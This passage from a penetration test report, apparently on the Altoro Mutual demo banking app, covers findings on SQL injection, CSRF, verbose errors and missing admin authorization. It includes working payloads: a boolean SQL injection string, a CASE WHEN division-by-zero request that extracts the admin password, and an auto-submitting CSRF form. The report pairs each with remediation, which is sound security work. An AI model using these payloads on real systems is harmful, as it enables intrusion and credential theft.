the potential business impact is significant.

JavaScript execution through stored feedback has been confirmed. Administrator account compromise, sensitive
data disclosure, and unauthorized administrative operations have not been independently demonstrated.

#### Remediation

**Required Fix**

- Apply context-aware HTML output encoding to all user-controlled feedback data rendered by `admin/feedbackReview.jsp`.
- Treat data retrieved from the database as untrusted regardless of whether it was previously validated
  or escaped.
- Ensure that stored feedback values are rendered as non-executable text.
- Do not rely on SQL escaping as a defense against XSS.

**Recommended Security Improvements**

- Use established output encoding libraries, such as OWASP Java Encoder.
- Implement server-side input validation based on the expected format, length, and business requirements of each feedback parameter.
- Review all JSP pages and other application components that render stored user-controlled data.
- Implement a restrictive Content Security Policy (CSP) as an additional defense-in-depth measure.
- Review existing stored feedback records for malicious content and safely remove affected records where necessary.
- Consider temporarily disabling feedback retention until the underlying vulnerability is remediated.

**Regression Testing**

- Add automated Stored XSS regression tests covering the `name` and `email_addr` parameters.
- Verify that stored HTML and JavaScript content is rendered as non-executable text on the administrative
  feedback review page.
- Verify that output encoding remains effective when feedback retention is enabled.
- Verify that previously stored untrusted feedback data is safely rendered after remediation.
- Verify that legitimate feedback submission, persistence, and administrative review functionality continue to operate correctly.

---

<a id="detail-doc-003"></a>

### <li>F-015 — SQL Injection in Feedback Submission Function</li>

**Severity:** High (Preliminary)

**Affected Endpoint:** `POST /altoromutual/sendFeedback`

**Affected Parameter:** `name`

**CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)

**OWASP WSTG Reference:** WSTG-INPV-05 (Testing for SQL Injection)

**OWASP Top 10:** A03:2021 — Injection

**Prerequisite:** Feedback retention must be enabled through the `enableFeedbackRetention` configuration property.

**Status:** SQL Injection confirmed through source code review and server-side log analysis; exploitation impact pending further validation.

#### Description

The feedback submission functionality is vulnerable to SQL Injection through the user-controlled `name` parameter.

The application directly concatenates user-supplied input into a SQL INSERT statement without using parameterized
queries.

Although SQL escaping is applied to the `email`, `subject`, and `comments` parameters, the `name` parameter is passed
to the database persistence function without equivalent SQL escaping.

The application catches database exceptions and logs them server-side without returning detailed error messages to the client.

Consequently, the absence of client-visible SQL errors does not indicate that the application is protected against SQL Injection.

#### Source Code Analysis

**1. Inconsistent SQL Escaping — `OperationsUtil.java`**

Location: `OperationsUtil.sendFeedback()` (Lines 119–128)

Source code review identified inconsistent handling of user-controlled feedback parameters.

| Parameter | SQL Escaping |
|---|---|
| `name` | Not Applied |
| `email` | Applied |
| `subject` | Applied |
| `comments` | Applied |

```java
        public static String sendFeedback(String name, String email,
                        String subject, String comments) {

                if (ServletUtil.isAppPropertyTrue("enableFeedbackRetention")) {
                        email = StringEscapeUtils.escapeSql(email);
                        subject = StringEscapeUtils.escapeSql(subject);
                        comments = StringEscapeUtils.escapeSql(comments);

                        long id = DBUtil.storeFeedback(name, email, subject, comments);
                        return String.valueOf(id);
                }

                return null;
        }
```

**2. Unsafe SQL Query Construction — `DBUtil.java`**

Location: `DBUtil.storeFeedback()` (Line 524)

The database persistence function constructs a SQL INSERT statement by directly concatenating user-controlled values
instead of using parameterized queries.

```java
public static long storeFeedback(String name, String email, String subject, String comments) {
                try{ 
                        Connection connection = getConnection();
                        Statement statement = connection.createStatement();
                        statement.execute("INSERT INTO FEEDBACK (NAME,EMAIL,SUBJECT,COMMENTS) VALUES ('"+name+"', '"+email+"', '"+subject+"', '"+comments+"')", Statement.RETURN_GENERATED_KEYS);
                        ResultSet rs= statement.getGeneratedKeys();
                        long id = -1;
                        if (rs.next()){
                                id = rs.getLong(1);
                        }
                        return id;
                } catch (SQLException e){
                        Log4AltoroJ.getInstance().logError(e.getMessage());
                        return -1;
                }
        }

```

This violates the fundamental security requirement that untrusted input must remain separate from executable SQL query logic.

**3. Vulnerable Data Flow**

User-controlled `name` parameter
→ FeedbackServlet
→ OperationsUtil.sendFeedback()
→ DBUtil.storeFeedback()
→ Dynamically constructed SQL INSERT statement
→ Database execution

#### Evidence / Proof of Concept

Testing was performed in the local laboratory environment with feedback retention enabled.

A feedback submission request containing a single quote in the `name` parameter was submitted to the application.

**HTTP Request**

```http
POST /altoromutual/sendFeedback HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Content-Length: 124

cfile=comments.txt&name=test'&email_addr=testuser3@gmail.com&subject=test+subject+2&comments=test+comment+2&submit=+Submit+
```

**HTTP Response**

The application returned the generic feedback acknowledgment without displaying a database error.

```http
HTTP/1.1 200 

	<div class="fl" style="width: 99%;">
		
		 <h1>Thank You</h1>
		 
		 <p>Thank you for your comments, test'.  They will be reviewed by our Customer Service staff and given the full attention that they deserve. 
		  
			 Our reply will be sent to your email: testuser3@gmail.com
		
		</p>
		
		<br><br>
		<h3>Details of your feedback submission</h3>
		<p>
		
		</p>
		
```

**Server-Side Log Evidence**

The corresponding database exception was identified in the application log file:

`AltoroLog.log`

```log
2026-12-13 16:16:13 ERROR Lexical error at line 1, column 74.  Encountered: "@" (64), after : "".
2026-12-13 16:17:24 ERROR Lexical error at line 1, column 74.  Encountered: "@" (64), after : "".
2026-12-13 16:17:31 ERROR Lexical error at line 1, column 74.  Encountered: "@" (64), after : "".
2026-12-13 18:31:38 ERROR Lexical error at line 1, column 80.  Encountered: "@" (64), after : "".
2026-12-13 18:32:06 ERROR Lexical error at line 1, column 80.  Encountered: "@" (64), after : "".
```

The server-side log recorded a SQL lexical error associated with the submitted input.

Combined with the source code evidence, this demonstrates that user-controlled input reaches the SQL statement
without adequate separation from SQL syntax.

| Test Case | Expected Result | Actual Result | Status |
|---|---|---|---|
| SQL Query Construction | User input treated strictly as data | User input directly concatenated into SQL statement | Fail |
| SQL Special Character Handling | Input safely processed without altering SQL syntax | Derby SQL lexical error recorded | Fail |
| Database Error Disclosure | Internal database errors not exposed to the client | Generic feedback acknowledgment returned | Pass |

**The SQL Injection vulnerability was confirmed through source code review and server-side log analysis, despite
the absence of client-visible database errors.**

#### Impact

The application fails to maintain a security boundary between user-controlled input and executable SQL syntax.

Depending on the database engine, database permissions, query execution mechanism, and supported SQL syntax,
potential consequences include:

- Unauthorized manipulation of SQL statement logic.
- Unauthorized modification of database records.
- Compromise of application data integrity.
- Disruption of feedback persistence.
- Potential unauthorized database access.
- Increased privacy, regulatory, and compliance risks.

The absence of client-visible database errors limits direct error-based observation but does not eliminate
the underlying SQL Injection vulnerability.

Unauthorized data extraction, arbitrary database modification, and broader database compromise have not been independently demonstrated.

#### Remediation

**Required Fix**

- Replace dynamically constructed SQL statements in `DBUtil.storeFeedback()` with parameterized queries
  using Java `PreparedStatement`.
- Parameterize all feedback fields, including `name`, `email`, `subject`, and `comments`.
- Ensure that user-controlled input is treated strictly as data rather than executable SQL syntax.
- Do not rely on manual SQL escaping as the primary defense against SQL Injection.

**Recommended Security Improvements**

- Review other database access functions for unsafe SQL statement construction.
- Apply parameterized queries consistently throughout the application.
- Enforce the principle of least privilege for database accounts.
- Maintain generic client-facing error messages while securely logging database exceptions server-side.
- Implement appropriate server-side input validation as an additional defense-in-depth measure.

**Regression Testing**

- Add automated SQL Injection regression tests covering all feedback parameters.
- Verify that SQL special characters are treated as literal data.
- Verify that user-controlled input cannot modify SQL statement logic.
- Verify that legitimate feedback containing apostrophes and other special characters is stored correctly.
- Verify that feedback persistence functions correctly when feedback retention is enabled.
- Verify that database errors do not expose internal implementation details to the client.

---

<a id="detail-doc-004"></a>

### <li>F-016 — SQL Injection in Credit Card Application Password Verification</li>

**Severity:** High (Provisional)

**Affected Endpoint:** `POST /altoromutual/bank/ccApply`

**Affected Parameter:** `passwd`

**CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)

**OWASP WSTG Reference:** WSTG-INPV-05 (Testing for SQL Injection)

**OWASP Top 10:** A03:2021 – Injection

#### Description

The credit card application endpoint is vulnerable to Boolean-Based Blind SQL Injection through the user-controlled `passwd` parameter.

The application passes the supplied password to `DBUtil.isValidUser()` for credential verification.

The SQL injection vulnerability allows an authenticated attacker to manipulate the underlying SQL query logic and bypass the secondary password verification mechanism.

Manual testing confirmed that a crafted SQL injection payload resulted in the application displaying the credit card application success page despite an invalid password.

This compromises the integrity of the application's password revalidation process.

#### Evidence / Proof of Concept

**Automated Detection Using sqlmap**

sqlmap identified the following injection point:

- Parameter: `passwd` (POST)
- Injection Type: Boolean-Based Blind
- Back-end DBMS: Apache Derby
- Total HTTP Requests: 44

**Identified Payload:**

```sql
passwd=admin' AND 5218=5218 AND 'Medc'='Medc
```

**Manual Vulnerability Validation**

A Boolean-Based SQL Injection payload was submitted through the `passwd` parameter:

```http
POST /altoromutual/bank/ccApply HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded

passwd=test'+OR+5218%3d5218+OR+'Medc'%3d'Medc&Submit=Submit
```

**Observed Result:**

The application returned the following success message:

```text
Your new Altoro Mutual Gold VISA with a $10000 and 7.9% APR will be sent in the mail.
```

The application displayed the success page instead of the expected password verification failure message:

```text
Login Failed: We're sorry, but this username or password was not found in our system.
```

#### Impact

An authenticated attacker may exploit this vulnerability to bypass the secondary password verification mechanism protecting the credit card application workflow.

Potential consequences include:

- Unauthorized access to functionality intended to require password revalidation.
- Bypass of the application's secondary authentication control.
- Compromise of the integrity of authentication-related business logic.
- Potential unauthorized access to additional database functionality, depending on the underlying SQL query and database permissions.

Actual credit card issuance and broader database compromise have not been demonstrated.

#### Remediation

- Replace dynamically constructed SQL queries with parameterized queries using Java `PreparedStatement`.
- Ensure all user-controlled values are treated strictly as data rather than executable SQL syntax.
- Review `DBUtil.isValidUser()` and other authentication-related database functions for unsafe SQL construction.
- Apply parameterized queries consistently throughout the application.
- Enforce the principle of least privilege for database accounts.
- Ensure that sensitive operations continue to enforce proper server-side authentication and authorization controls.

---


<a id="detail-doc-005"></a>

### <li>F-017 — Direct Access to Credit Card Application Success Page Without Password Revalidation</li>

**Severity:** Low (Provisional)

**Affected Endpoint:** `GET /altoromutual/bank/applysuccess.jsp`

**CWE:** CWE-862 (Missing Authorization)

**OWASP WSTG Reference:** WSTG-ATHZ-03 (Testing for Bypassing Authorization Schema)

#### Description

The application allows authenticated users to directly access the credit card application success page without completing the required password revalidation process.

The intended application workflow requires users to re-enter their password before accessing the success page. However, the `applysuccess.jsp` page does not independently verify whether the user has successfully completed the password verification process.

Although the application implements an `AuthFilter` to enforce authentication for resources under `/bank/*`, the filter only checks whether a valid authenticated user exists in the HTTP session. It does not verify whether the user has completed the required password revalidation.

As a result, an authenticated user can bypass the intended password revalidation workflow by directly requesting the success page.

#### Evidence / Proof of Concept

**Direct HTTP Request**

```http
GET /altoromutual/bank/applysuccess.jsp HTTP/1.1
Host: 127.0.0.1:8082
Cookie: JSESSIONID=<VALID_SESSION_TOKEN>
```

**Observed Result:**

The application directly returned the credit card application success page without requiring the user to submit a password through `CCApplyServlet`.

The following success message was displayed:

```text
Your new Altoro Mutual Gold VISA with a $10000 and 7.9% APR will be sent in the mail.
```

**Source Code Analysis**

The `web.xml` configuration maps the `AuthFilter` to all resources under `/bank/*`.

```xml
<filter-mapping>
    <filter-name>AuthFilter</filter-name>
    <url-pattern>/bank/*</url-pattern>
    <dispatcher>FORWARD</dispatcher>
    <dispatcher>INCLUDE</dispatcher>
    <dispatcher>REQUEST</dispatcher>
    <dispatcher>ERROR</dispatcher>
</filter-mapping>
```

However, `AuthFilter` only checks whether the current session contains an authenticated `User` object.

It does not enforce the password revalidation requirement.

Furthermore, `applysuccess.jsp` does not independently verify whether password revalidation has been completed before displaying the success page.

#### Impact

An authenticated user can bypass the intended password revalidation workflow and directly access the credit card application success page.

Potential consequences include:

- Bypass of the application's password revalidation requirement.
- Unauthorized access to functionality intended to require password confirmation.
- Inconsistent enforcement of the application's intended business workflow.

Actual credit card application creation or issuance was not demonstrated. The application currently displays a static success message without performing a persistent credit card application operation.

#### Remediation

- Enforce password revalidation server-side before allowing access to the success page.
- Maintain a server-side verification state associated with the current session.
- Ensure that the verification state is established only after successful password validation.
- Prevent direct access to the success page unless the required password verification has been completed.
- Clear the verification state after the intended workflow is completed.

---

<a id="detail-doc-006"></a>

### <li>F-018 — Conditional Error-Based SQL Injection in Administrative Account Creation</li>

**Severity:** High (Confirmed)

**Affected Endpoint:** `POST /altoromutual/admin/addAccount`

**Affected Parameters:** `username`, `accttypes`

**CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)

**OWASP WSTG Reference:** WSTG-INPV-05 (Testing for SQL Injection)

#### Description

The application is vulnerable to SQL Injection in the administrative account creation functionality due to improper handling of user-controlled input.

The `AdminServlet` retrieves the `username` and `accttypes` parameters from the HTTP request and passes them directly to the `DBUtil.addAccount()` method.

Although the servlet performs basic null and empty-value validation, it does not prevent user-controlled input from interfering with SQL statement construction.

The `DBUtil.addAccount()` method constructs an SQL INSERT statement through direct string concatenation and executes it using a JDBC `Statement` object rather than a parameterized `PreparedStatement`.

Furthermore, database exceptions are returned directly to the client, exposing internal database error information.

Manual testing confirmed conditional error-based SQL injection in the `accttypes` parameter. Although the affected SQL statement is an INSERT operation rather than a SELECT query, the injected value is placed within the `BALANCE` column position of the `VALUES` clause, allowing a boolean condition to be evaluated as part of a type-cast expression. By forcing a division-by-zero exception (`1/0`) on a false condition and a valid numeric cast on a true condition, the application's response (success message vs. SQL exception) was used as a reliable out-of-band signal, enabling full boolean-based data extraction through the error channel.

Using this technique, the `USER_ID` and `PASSWORD` values of the `admin` record in the `PEOPLE` table were successfully extracted character by character, confirming that arbitrary data in the underlying database is accessible to an authenticated administrative user through this endpoint.

#### Evidence / Proof of Concept

**Baseline HTTP Request**

```http
POST /altoromutual/admin/addAccount HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<VALID_SESSION_TOKEN>

username=luckyturtle&accttypes=Checking
```

**Observed Result:**

```text
Requested operation has completed successfully.
```

**SQL Error Disclosure**

Malformed input triggered the following database exceptions, confirming that user-controlled input reaches SQL parsing and type-checking:

```text
java.sql.SQLSyntaxErrorException: Syntax error: Encountered "" at line 1, column 142.
java.sql.SQLSyntaxErrorException: The number of values assigned is not the same as the number of specified or implied columns.
java.sql.SQLSyntaxErrorException: Types 'CHAR' and 'INTEGER' are not type compatible. Neither type is assignable to the other type.
```

**Confirmed Conditional Error-Based Extraction**

The following payload was used to test individual characters of the `admin` user's password, one position at a time, by casting a conditional expression into the `BALANCE` column:

```http
POST /altoromutual/admin/addAccount HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<ADMIN_SESSION_TOKEN>

username=luckyturtle&accttypes=IRA', CAST((CASE WHEN (SELECT SUBSTR(PASSWORD,2,1) FROM PEOPLE WHERE USER_ID='admin')='d' THEN 1 ELSE (1/0) END) AS DOUBLE)) -- 
```

**Result:**

```text
Requested operation has completed successfully.
```

A true condition (matching character) resulted in a successful insert, while a false condition reliably triggered a `java.sql.SQLSyntaxErrorException` due to the forced division-by-zero evaluation. By iterating this payload across each character position and the full alphanumeric character set, the tester was able to incrementally reconstruct the `PASSWORD` value associated with the `admin` account stored in the `PEOPLE` table, without reading any query result directly from the HTTP response.

This confirms that the conditional error-based channel is sufficient to exfiltrate arbitrary column values from the `PEOPLE` table (and, by extension, any table reachable by the underlying database connection), using only the presence or absence of a SQL exception as the oracle.

**Attempted Direct Error-Based Extraction**

A direct error-based extraction technique (forcing a type-conversion exception on the target column, e.g., `CAST(PASSWORD AS INTEGER)`) was also attempted. However, the database's exception message did not reflect the original string value, indicating that the tested configuration does not expose source data through type-conversion error messages. As a result, data extraction was instead achieved through the conditional boolean-based technique described above.

**Automated SQL Injection Testing**

SQLmap was used against the affected endpoint using boolean-based, error-based, stacked-query, and time-based techniques. Automated detection was unsuccessful, as sqlmap's default detection logic is based on identifying differences associated with WHERE/HAVING clause conditions and does not natively account for injection points located within an INSERT ... VALUES list.

The vulnerability was instead identified and confirmed through manual testing, source code review, and construction of a custom conditional expression (`CASE WHEN ... THEN ... ELSE (1/0) END`) tailored to the INSERT statement's syntactic context.

#### Impact

The vulnerability allows user-controlled input to interfere with SQL statement execution during administrative account creation, enabling data exfiltration from the underlying database.

Confirmed consequences:

- Confirmed extraction of the `admin` account's credentials (`USER_ID`, `PASSWORD`) stored in the `PEOPLE` table via conditional error-based injection.
- Confirmed disclosure of internal database structure (table names, column names, database error details) through unhandled exception responses.

Potential consequences (not independently verified, but technically plausible given the confirmed injection channel):

- Extraction of credentials or sensitive data belonging to other application users.
- Unauthorized modification of database records via stacked queries, if supported by the underlying JDBC configuration.
- Compromise of database integrity and confidentiality beyond the `PEOPLE` and `ACCOUNTS` tables.

The actual extent of further exploitation depends on database configuration, database user privileges, and whether stacked query execution is supported by the JDBC driver/connection settings.

#### Remediation

- Replace dynamically constructed SQL statements with parameterized queries using `PreparedStatement`.
- Ensure that all user-controlled values are passed as bound parameters rather than concatenated into SQL statements.
- Implement server-side allowlist validation for supported account types.
- Validate that the specified username corresponds to an existing user.
- Enforce appropriate server-side authentication and authorization for administrative account creation.
- Apply the principle of least privilege to the application's database account (e.g., restrict read access to tables outside of application scope).
- Return generic error messages to clients instead of exposing database exception details.
- Record detailed database exceptions in protected server-side logs, not in the HTTP response body.
- Store user credentials using a strong, salted password hashing algorithm instead of plaintext (observed during source code review: `PASSWORD VARCHAR(20)` column with no hashing applied).
- Implement security regression tests to verify that user-controlled input cannot alter SQL statement structure or type-cast behavior.

---

<a id="detail-doc-007"></a>

### <li>F-019 — Information Disclosure via Verbose Database Error Messages</li>

**Severity:** Medium

**Affected Endpoint:** `POST /altoromutual/admin/addAccount`

**Affected Parameters:** `username`, `accttypes`

**CWE:** CWE-209 (Generation of Error Message Containing Sensitive Information) / CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)

**OWASP WSTG Reference:** WSTG-ERRH-01 (Testing for Improper Error Handling)

#### Description

The administrative account creation endpoint discloses detailed, unhandled database exception messages directly in the HTTP response body when malformed or unexpected input is submitted.

Source code review of `DBUtil.addAccount()` identified the root cause:

```java
public static String addAccount(String username, String acctType) {
    try {
        Connection connection = getConnection();
        Statement statement = connection.createStatement();
        statement.execute("INSERT INTO ACCOUNTS (USERID,ACCOUNT_NAME,BALANCE) VALUES ('"+username+"','"+acctType+"', 0)");
        return null;
    } catch (SQLException e) {
        return e.toString();
    }
}
```

Rather than catching the `SQLException` and returning a generic, user-safe message, the application returns the full `e.toString()` output — the raw JDBC exception message — which is then rendered directly on the `admin.jsp` page returned to the client.

This behavior allows a user who can reach this endpoint to progressively enumerate internal database implementation details simply by submitting different malformed inputs and observing the resulting error text, without needing any other diagnostic access to the server.

This issue is closely related to, but distinct from, the SQL Injection finding affecting the same endpoint (see "Conditional Error-Based SQL Injection in Administrative Account Creation"). The injection vulnerability allows SQL syntax to be manipulated; this finding concerns the fact that **any** resulting database exception — injection-related or not — is disclosed verbatim to the client. Even if the injection flaw is remediated by switching to parameterized queries, this error-handling weakness would persist unless addressed independently, and would continue to expose internal implementation details for any other error condition (e.g., connection failures, constraint violations, data truncation).

#### Evidence / Proof of Concept

Submitting varied malformed input to the `accttypes` parameter returned the following raw exception messages, each exposing progressively more detail about the underlying database schema and implementation:

**1. SQL syntax error (confirms input reaches the SQL parser):**
```text
Error: java.sql.SQLSyntaxErrorException: Syntax error: Encountered "" at line 1, column 142.
```

**2. Function-parsing error:**
```text
Error: java.sql.SQLSyntaxErrorException: Syntax error: Encountered "SUBSTRING" at line 1, column 100.
```

**3. Schema enumeration — confirms the underlying table name is not `USERS`:**
```text
Error: java.sql.SQLSyntaxErrorException: Table/View 'USERS' does not exist.
```

**4. Schema lookup error:**
```text
Error: java.sql.SQLSyntaxErrorException: Schema 'INFORMATION_SCHEMA' does not exist
```

**5. Structural/type validation errors — confirm column count and column type information:**
```text
Error: java.sql.SQLSyntaxErrorException: The number of values assigned is not the same as the number of specified or implied columns.
Error: java.sql.SQLSyntaxErrorException: Types 'CHAR' and 'INTEGER' are not type compatible. Neither type is assignable to the other type.
Error: java.sql.SQLDataException: Invalid character string format for type INTEGER.
```

Through iterative testing of these responses alone (independent of the confirmed SQL injection), a tester was able to determine:

- The actual underlying table is named `PEOPLE` rather than the assumed `USERS`.
- Column count and column data types for the `ACCOUNTS` table.

This information meaningfully reduced the effort required to construct a working SQL injection payload (see related Finding) and would similarly assist an attacker in profiling the database for other attack techniques, independent of whether the injection point itself is later fixed.

#### Impact

- Discloses the backend database engine and version characteristics, narrowing the attack surface an attacker must otherwise fingerprint through blind techniques.
- Discloses internal schema details (table names, column names, column counts, column data types), directly accelerating the construction of targeted SQL injection payloads (as demonstrated in the related SQL Injection finding).
- Discloses internal application/library stack trace information (fully qualified exception class names), which can assist an attacker in identifying known vulnerabilities associated with specific library versions.
- Increases the overall attack surface by providing a reliable, low-effort oracle for iterative probing of backend behavior, even in scenarios where the underlying injection vulnerability is otherwise mitigated.

This finding does not by itself grant data access or allow data modification — its impact is to materially assist and accelerate other attacks (primarily the SQL Injection finding) rather than to constitute a standalone compromise.

#### Remediation

- Do not return raw exception objects (`e.toString()`, stack traces, or driver-level messages) in HTTP responses under any circumstance.
- Catch exceptions at the servlet/controller layer and return a generic, static error message to the client (e.g., "An error occurred while processing your request. Please contact support.").
- Log full exception details, including stack traces, to a protected server-side logging mechanism (not accessible to end users) for internal troubleshooting.
- Apply this remediation independently of, and in addition to, fixing the underlying SQL Injection vulnerability — generic error handling should be enforced as a defense-in-depth control across the entire application, not only on this endpoint.
- Consider implementing a centralized exception-handling filter/interceptor to ensure consistent, safe error responses across all servlets.
- Disable detailed server/framework error pages (stack traces, version banners) in any production or production-like environment.

---

<a id="detail-doc-008"></a>

### <li>F-020 — Cross-Site Request Forgery (CSRF) in Administrative Account Creation</li>

**Severity:** High

**Affected Endpoint:** `POST /altoromutual/admin/addAccount`

**Affected Parameters:** `username`, `accttypes`

**CWE:** CWE-352 (Cross-Site Request Forgery)

**OWASP WSTG Reference:** WSTG-SESS-05 (Testing for Cross Site Request Forgery)

#### Description

The administrative account creation endpoint is vulnerable to Cross-Site Request Forgery. The `admin.jsp` "Add an account to an existing user" form submits a standard `POST` request authenticated solely via the `JSESSIONID` session cookie, with no anti-CSRF token, no `SameSite` cookie, no `Origin`/`Referer` validation, and no re-authentication step.

As a result, if an authenticated administrator visits an attacker-controlled web page (or opens a malicious email/link) while their administrative session is active in the same browser, the browser will automatically attach the valid session cookie to a forged cross-origin request, causing the server to process it as a legitimate, authenticated administrative action.

This allows an attacker to perform privileged account-management actions — such as adding accounts to arbitrary users or (per the related password-change functionality on the same page) potentially modifying user passwords — without the administrator's knowledge or consent, simply by getting them to load a malicious page while logged in.

#### Evidence / Proof of Concept

The following CSRF proof-of-concept HTML, generated via Burp Suite Professional's "Generate CSRF PoC" feature from the captured `addAccount` request, was hosted and opened in the same browser session as an authenticated `administrator` session:

```html
<html>
  <body>
    <form action="http://127.0.0.1:8082/altoromutual/admin/addAccount" method="POST">
      <input type="hidden" name="username" value="sspeed" />
      <input type="hidden" name="accttypes" value="IRA" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

**Observed Result:**

Upon loading this page, the form auto-submitted via the embedded script without any user interaction beyond opening the page. The browser automatically attached the active `JSESSIONID` session cookie to the cross-origin request. The server processed the request as a legitimate authenticated administrative action, and a new `IRA` account was successfully added to the `sspeed` user account — confirmed by subsequently reviewing `sspeed`'s account list and observing the new account.

This confirms that:

- The endpoint performs no validation of a CSRF token.
- The endpoint performs no validation of the `Origin` or `Referer` headers to confirm the request originated from the application itself.
- Session cookie behavior does not prevent the cookie from being sent on a cross-origin, auto-submitted POST request (consistent with a missing or permissive `SameSite` cookie attribute).
- No re-authentication, confirmation step, or secondary verification is required before a privileged account-modification action is executed.

#### Impact

An attacker who can induce a logged-in administrator to visit an attacker-controlled page (via phishing, a malicious link, a compromised third-party site, or an embedded malicious ad/iframe) can silently perform privileged actions on their behalf, including but not limited to:

- Adding arbitrary account types to any existing user account.
- Potentially changing any user's password via the same page's "Change user's password" form, using an identical attack pattern — which could lead to full account takeover of any user, including other administrators, if that form shares the same lack of CSRF protection.
- Performing these actions entirely without the administrator's awareness, as the forged request completes silently in the background with no visible page transition required (per the PoC's use of `history.pushState` to mask navigation).

Because this endpoint is reachable by an authenticated administrative session, the practical impact is equivalent to the attacker temporarily borrowing the administrator's privileges for a single forged action — including, in combination with the related SQL Injection finding, potentially chaining a forged request to trigger data exfiltration without the administrator ever knowingly submitting an injection payload themselves.

#### Remediation

- Implement anti-CSRF tokens (synchronizer token pattern) on all state-changing forms, including `admin.jsp`'s account-creation and password-change forms, and validate the token server-side on every request.
- Set the `SameSite` attribute on session cookies to `Strict` or `Lax` to prevent the browser from attaching the session cookie to cross-origin requests.
- As an additional safeguard, verify on the server that the `Origin` header matches the application's expected origin. If `Origin` is absent, check the origin of the URL in the `Referer` header.

---

<a id="detail-doc-009"></a>

### <li>F-021 — Broken Access Control — Missing Function-Level Authorization on Administrative Endpoint</li>

**Severity:** Critical

**Affected Endpoint:** `POST /altoromutual/admin/addAccount`

**Affected Parameters:** `username`, `accttypes`

**CWE:** CWE-862 (Missing Authorization) / CWE-285 (Improper Authorization)

**OWASP Top 10 Reference:** A01:2021 – Broken Access Control

**OWASP WSTG Reference:** WSTG-ATHZ-02 (Testing for Bypassing Authorization Schema), WSTG-ATHZ-03 (Testing for Privilege Escalation)

#### Description

The administrative account-management endpoint `/altoromutual/admin/addAccount` performs no server-side authorization check to verify that the requesting session belongs to a user with administrative privileges.

While the application's navigation UI only displays the "ADMINISTRATION" menu (and the `admin.jsp` page containing the "Add an account to an existing user" form) to users logged in as `administrator`, this restriction exists **only at the presentation layer**. The underlying endpoint itself accepts and fully processes requests from any authenticated session, regardless of the account's assigned role.

Testing confirmed that a standard, non-administrative user account (`sspeed`) was able to:

1. **Vertical privilege escalation** — directly invoke the administrative `addAccount` endpoint using their own, non-administrative session, successfully adding a new account type to their own user record (an action that should require administrative privileges).
2. **Horizontal + vertical privilege escalation (combined)** — using that same non-administrative session, add a new account type to a **different** user's record (`jsmith`), despite having no legitimate relationship to or administrative authority over that account.

This confirms that the endpoint relies solely on the presence of a valid, authenticated session (`JSESSIONID`) and performs no check of the session's associated role (e.g., `admin` vs. `user`, per the `ROLE` column observed in the `PEOPLE` table during source code review) before executing privileged account-management logic.

#### Evidence / Proof of Concept

**Test 1 — Vertical Privilege Escalation (non-admin user targeting their own account)**

Request sent using a valid session belonging to the non-administrative user `sspeed`:

```http
POST /altoromutual/admin/addAccount HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<SSPEED_SESSION_TOKEN>

username=sspeed&accttypes=IRA
```

**Result:** the request succeeded, and a new IRA account was added to the `sspeed` user's account list, despite `sspeed` holding only standard user privileges (`ROLE = 'user'` per the `PEOPLE` table schema).

**Test 2 — Combined Horizontal and Vertical Privilege Escalation (non-admin user targeting another user's account)**

Using the same `sspeed` session, the `username` parameter was changed to target a different user account:

```http
POST /altoromutual/admin/addAccount HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<SSPEED_SESSION_TOKEN>

username=jsmith&accttypes=IRA
```

**Result:**  the request succeeded, and a new IRA account was added to the `jsmith` user's account list, confirming that `sspeed`'s non-administrative session was able to perform an administrative action affecting an entirely unrelated user account.

Both tests were repeated and confirmed consistent with the behavior observed in the `administrator`-authenticated baseline request documented in the related SQL Injection and CSRF findings, demonstrating that the endpoint's behavior is identical regardless of the requesting user's actual role.

**Test 3 — Standard user escalating against the administrator account itself**

Using the same `sspeed` session, the `username` parameter was set to target the `administrator` account directly:

```http
POST /altoromutual/admin/addAccount HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<SSPEED_SESSION_TOKEN>

username=admin&accttypes=IRA
```

**Result:** The request succeeded, and a new IRA account was added to the `admin` user's own account list — confirming that a standard, non-administrative user session can modify data belonging to the highest-privileged account in the application, not merely accounts of equal or lower privilege.


#### Impact

This is a critical access control failure with severe downstream consequences:

- **Any authenticated user, regardless of role, can perform administrative account-management actions**, completely undermining the application's role-based access control model.
- Combined with the related CSRF finding, the practical attack surface is significantly worsened: an attacker no longer needs to compromise or forge a request from an **administrator's** session specifically — forging a request from **any** authenticated user's session (including the lowest-privileged accounts) is sufficient to achieve the same privileged outcome, substantially lowering the bar for exploitation.
- If the same lack of server-side authorization extends to the "Change user's password" functionality on the same `admin.jsp` page (not independently verified in this test, but sharing the same servlet and session-handling logic), any authenticated user could potentially reset the password of **any other user, including other administrators**, leading to full account takeover across the application.
- Combined with the confirmed SQL Injection finding on this same endpoint, any authenticated user — not just an administrator — can leverage the conditional error-based injection technique to exfiltrate arbitrary data from the underlying database, further amplifying the severity of that finding.
- The access control failure is not limited to peer-level accounts — a standard user session was able to modify data belonging to the `administrator` account itself. This demonstrates that the missing authorization check applies uniformly regardless of the relative privilege level of the requester or the target, meaning the lowest-privileged account in the application has effectively unrestricted write access to every other account, including the highest-privileged one.


#### Remediation

- Implement server-side authorization checks on every request to `/admin/*` endpoints, verifying that the authenticated session's associated role (e.g., the `ROLE` column in the `PEOPLE` table) is `admin` before processing the request. Do not rely on UI-level hiding of menu items as an access control mechanism.
- Apply this authorization check consistently across **all** functionality exposed under the `/admin/` path, including the password-change functionality, not only the account-creation endpoint tested here.
- Implement this check centrally (e.g., via a servlet filter or interceptor bound to the `/admin/*` URL pattern) rather than relying on per-servlet, ad hoc checks, to prevent future endpoints from being added without authorization enforcement.
- Return an explicit `403 Forbidden` response (or equivalent) for unauthorized access attempts, and log such attempts for security monitoring purposes.
